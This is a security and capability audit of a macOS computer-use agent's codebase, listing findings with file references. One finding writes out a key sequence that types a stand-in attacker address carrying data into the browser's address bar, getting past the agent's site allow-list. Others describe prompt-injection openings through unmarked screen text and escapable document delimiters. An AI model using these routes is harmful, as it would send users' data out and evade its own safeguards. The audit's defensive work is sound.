# Audit of our computer-use code, 2026-12-23

Branch `transcription-plus-tasks` at `130c56a`, read on an M5 Pro. Read: `recipe.py` (prompt, parser, safety checks, first part of the loop), the reading and clicking parts of `panel.swift`, `memory.py`, `claude_code.py`, `sessions.py`, `world.py`, `macos/build.sh`. Not read: the lip-reading code. No real click was made. Tests on the untouched tree: 1449 passed, 1 skipped, 94 s.

## Strong already
- A1 Every step is parsed and refused unless it is one of a fixed set; a guessed quit or log-out shortcut is refused. `src/silent_dive/recipe.py:416`
- A2 `open` only takes a list of known sites, the user's own pages and a few app links. `src/silent_dive/recipe.py:452`
- A3 Risky acts are judged by the control's real name, the model's own opinion and the request's words. `src/silent_dive/recipe.py:744`
- A4 Password fields are never read, nor anything under them. `src/silent_dive/panel.swift:479`
- A5 A named control or menu item runs with no model call. `src/silent_dive/recipe.py:1041`
- A6 Chromium and Electron apps are woken so that they list their controls. `src/silent_dive/panel.swift:628`
- A7 Several attributes are fetched in one round trip. `src/silent_dive/panel.swift:348`
- A8 There is a hidden exam and a yardstick against Codex's own agent on the same simulated sessions. `src/silent_dive/yardstick.py:1`

## Gaps in safety
- A9 **The address bar goes round the site list, unasked.** `press cmd+l`, `type evil.example/?d=...`, `press return` is run without a question, because Return in a field named "address" counts as a search. `open https://evil.example` is refused. Shown on the simulated Mac with a scripted planner standing in for a fooled one: the page was opened with the data in its address, the user was not asked. It shows that the check would not stop it, not that a real model can be fooled. `src/silent_dive/recipe.py:722`
- A10 **Our benchmark counts that as safe.** "Unsafe" means only sent, deleted, overwritten or bought. `src/silent_dive/sessions.py:53`
- A11 Names of controls, window titles and short values go to the planner with no word that they are data. Only the long text of a document and a picture carry that warning. `src/silent_dive/recipe.py:247`
- A12 The marks around a document's text (`<<<`, `>>>`) are fixed and not escaped, so a text can end the block itself and go on with "Request: ...". Shown by calling `describe`. `src/silent_dive/recipe.py:265`
- A13 No test or session puts hostile text on the screen. `tests/sessions/README.md:1`
- A14 There is no undo beyond the app's own cmd+z, and no backup before a file is changed. `src/silent_dive/actions.py:67`
- A15 What was planned is printed to the terminal; nothing is kept that a user can go through afterwards except the memory database. `src/silent_dive/recipe.py:1385`

## Gaps in ability
- A16 Named controls are pressed through Accessibility without the app in front, but typing, shortcuts and real clicks wait until it is in front, so the user cannot go on working. `src/silent_dive/panel.swift:659`
- A17 An app that lists only part of its controls gets no picture until the model asks for it, and no local text or icon recognition helps. `src/silent_dive/panel.swift:890`
- A18 A reading stops at 250 controls, 1 second and what is scrolled into view, and nothing tells the planner that something was cut. `src/silent_dive/panel.swift:475`
- A19 The planner gets at most 140 of them, again without a word. `src/silent_dive/recipe.py:248`
- A20 It never writes AppleScript, runs a Shortcut, or talks to a browser other than by its window. `src/silent_dive/recipe.py:28`
- A21 Names of risky buttons, menus and message apps are matched in English only. `src/silent_dive/recipe.py:97`
- A22 Only single-session use from its own box: no MCP server, no library call, no headless command to give it one request. `src/silent_dive/live.py:360`

## Gaps in proof
- A23 Every score comes from ten simulated apps we wrote ourselves or twelve drawn tasks. No public benchmark. `src/silent_dive/world.py:1`
- A24 The set used for tuning (`dev2`) is at 98 to 102 of 103, so it can hardly show progress any more. `plan/loops/step-12-overnight.md:92`
- A25 No continuous integration: there is no `.github` folder, so nobody outside sees that the 1450 tests pass. `pyproject.toml:1`

## Gaps in getting it to people
- A26 The app is signed ad hoc, without a developer certificate or notarization. `macos/build.sh:37`
- A27 The README has no picture, GIF or video. Its first three steps are about a blocked app, permissions and a dry run. `README.md:9`
- A28 The planner's loop is one function of 757 lines, hard for a newcomer to change safely. `src/silent_dive/recipe.py:1167`
- A29 Without tuning (about 15 minutes of recording and 25 of training) the lips are weak; typing works at once but is mentioned as a detail. `README.md:165`
- A30 The repository's name on GitHub is `slient-dive`, a typing error, with no topics. One star, no forks, no issues, on 2026-12-23. `README.md:7`
